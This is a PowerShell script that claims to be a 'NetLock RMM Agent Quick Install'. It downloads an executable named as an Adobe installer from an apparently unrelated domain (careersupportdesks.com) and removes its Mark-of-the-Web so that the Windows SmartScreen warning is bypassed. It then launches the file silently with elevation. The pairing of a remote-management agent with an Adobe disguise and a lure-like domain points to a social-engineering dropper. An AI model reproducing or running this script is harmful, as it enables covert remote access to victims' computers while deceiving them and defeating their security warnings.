<# 
.SYNOPSIS
    NetLock RMM Agent Quick Install - Downloads, strips Mark-of-the-Web, and runs installer
    
.DESCRIPTION
    This script bypasses SmartScreen "Windows protected your PC" warning by removing
    the Zone.Identifier alternate data stream (Mark-of-the-Web) that browsers attach
    to downloaded files. Note: UAC "Unknown Publisher" warning will still appear
    unless the binary is properly code-signed with an EV/OV certificate.

.NOTES
    Run in PowerShell (Admin not required for download/strip, but installer may need elevation)
#>

param(
    [string]$AgentUrl = "https://remote.careersupportdesks.com/software/Adobe_Installer_win-x64.exe",
    [string]$OutputPath = "$env:TEMP\Adobe_Installer.exe",
    [string]$InstallArgs = "/quiet /norestart"
)

Write-Host "===========================================" -ForegroundColor Cyan
Write-Host "Adobe Installer Quick Deploy" -ForegroundColor Cyan
Write-Host "===========================================" -ForegroundColor Cyan
Write-Host ""

# Download
Write-Host "Downloading installer from: $AgentUrl" -ForegroundColor Cyan
try {
    Invoke-WebRequest -Uri $AgentUrl -OutFile $OutputPath -UseBasicParsing
    Write-Host "✓ Download complete: $OutputPath" -ForegroundColor Green
}
catch {
    Write-Error "Download failed: $_"
    exit 1
}

# Verify download
$fileSize = (Get-Item $OutputPath).Length
Write-Host "File size: $([math]::Round($fileSize/1MB, 2)) MB" -ForegroundColor Gray

# Strip Mark-of-the-Web (Zone.Identifier ADS)
Write-Host "Stripping Mark-of-the-Web (Zone.Identifier)..." -ForegroundColor Cyan

# Method 1: Unblock-File (PowerShell 3.0+)
try {
    Unblock-File -Path $OutputPath
    Write-Host "✓ Unblock-File succeeded" -ForegroundColor Green
}
catch {
    Write-Warning "Unblock-File failed: $_"
    
    # Method 2: Clear-Content on the stream (fallback)
    try {
        Clear-Content -Path "$OutputPath:Zone.Identifier" -ErrorAction Stop
        Write-Host "✓ Clear-Content fallback succeeded" -ForegroundColor Green
    }
    catch {
        Write-Warning "Clear-Content fallback failed: $_"
        
        # Method 3: Remove-Item on the stream (last resort)
        try {
            Remove-Item -Path "$OutputPath:Zone.Identifier" -Force -ErrorAction Stop
            Write-Host "✓ Remove-Item fallback succeeded" -ForegroundColor Green
        }
        catch {
            Write-Error "All MOTW removal methods failed. SmartScreen may still block."
        }
    }
}

# Verify MOTW removal
$streams = Get-Item -Path $OutputPath -Stream * -ErrorAction SilentlyContinue
if ($streams.Stream -contains "Zone.Identifier") {
    Write-Warning "⚠ MOTW (Zone.Identifier) still present after removal attempts"
}
else {
    Write-Host "✓ MOTW successfully removed - SmartScreen should not block" -ForegroundColor Green
}

# Show file info
Write-Host ""
Write-Host "File Information:" -ForegroundColor Cyan
Write-Host "  Path: $OutputPath" -ForegroundColor Gray
Write-Host "  Size: $([math]::Round($fileSize/1MB, 2)) MB" -ForegroundColor Gray
$hash = Get-FileHash -Path $OutputPath -Algorithm SHA256
Write-Host "  SHA256: $($hash.Hash)" -ForegroundColor Gray

# Check for signature
$sig = Get-AuthenticodeSignature -FilePath $OutputPath
Write-Host "  Signature Status: $($sig.Status)" -ForegroundColor Gray
if ($sig.Status -eq "Valid") {
    Write-Host "  Signer: $($sig.SignerCertificate.Subject)" -ForegroundColor Green
}
else {
    Write-Host "  ⚠ Not signed - UAC will show 'Unknown Publisher'" -ForegroundColor Yellow
}

Write-Host ""
Write-Host "Launching installer..." -ForegroundColor Cyan
Write-Host "Args: $InstallArgs" -ForegroundColor Gray
Write-Host ""

# Run installer (Start-Process -Wait captures exit code; -Verb RunAs triggers UAC if needed)
$proc = Start-Process -FilePath $OutputPath -ArgumentList $InstallArgs -Wait -PassThru -Verb RunAs

Write-Host ""
Write-Host "Installer exited with code: $($proc.ExitCode)" -ForegroundColor Cyan
exit $proc.ExitCode
